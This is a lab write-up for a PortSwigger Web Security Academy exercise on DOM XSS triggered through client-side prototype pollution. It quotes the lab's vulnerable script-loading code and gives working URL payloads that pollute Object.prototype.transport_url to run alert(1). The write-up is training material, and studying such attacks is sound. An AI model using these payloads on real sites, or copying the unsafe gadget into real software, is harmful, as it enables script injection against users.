---
title: "DOM XSS via Client-Side Prototype Pollution | PortSwigger"
description: >-
  DOM XSS via Client-Side Prototype Pollution notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code-branch
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# DOM XSS via Client-Side Prototype Pollution

#### DOM XSS via Client-side Prototype Pollution

{% embed URL="https://portswigger.net/web-security/prototype-pollution/client-side/lab-prototype-pollution-dom-XSS-via-client-side-prototype-pollution" %}

#### Lab Context

The application is vulnerable to a **XSS DOM** triggered by a **prototype pollution** (client-side). /
Purpose: **polute `Object.prototype`** with a useful property, find a **gadget** in the JS that operates it, then run `alert()`.

### 1) Observation of the Pollution of the Prototype

#### Pollution Source (in URL)

Properties can be injected into `__proto__` via the parameters:

<pre class="language-JavaScript"><code class="lang-JavaScript"><strong>/?__proto__[foo]=bar
</strong></code></pre>

#### Control in Console

After navigation, it is checked that the property "fail" in all objects:

```javascript
console.log({}.foo)
```

<figure><img src="../../.gitbook/assets/image (128).png" alt="" width="563"><figcaption></figcaption></figure>

### 2) Client Vulnerable Code

The site contains a logic of

```javascript
async function logQuery(url, params) {
    try {
        await fetch(url, {method: "post", keepalive: true, body: JSON.stringify(params)});
    } catch(e) {
        console.error("Failed storing query");
    }
}

async function searchLogger() {
    let config = {params: deparam(new URL(location).searchParams.toString())};

    if(config.transport_url) {
        let script = document.createElement('script');
        script.src = config.transport_url;
        document.body.appendChild(script);
    }

    if(config.params && config.params.search) {
        await logQuery('/logger', config.params);
    }
}

window.addEventListener("load", searchLogger);
```

Key point: the code reads **`config.transport_url`** and uses it as **source of a `<script>`**.

### 3) Identified Exploitable Gadget

#### Gadget

* `config.transport_url`

#### Why This Is Dangerous

If `transport_url` exists (even via the prototype), the script does:

* create a `<script>`
* `script.src = config.transport_url`
* integration into the DOM

So we can force the browser to load a script from a controlled URL.

### 4) Operation: Trigger the XSS

#### Payload (pollution + Execution)

`Object.prototype.transport_url` is polluted with a `data:` URL that runs `alert(1)`:

```javascript
?__proto__[transport_url]=data:,alert(1)
```

<figure><img src="../../.gitbook/assets/image (115).png" alt=""><figcaption></figcaption></figure>

#### DOM Side Effect

The code ends up generating something equivalent to:

```javascript
<script src="data:,alert(1)"></script>
```
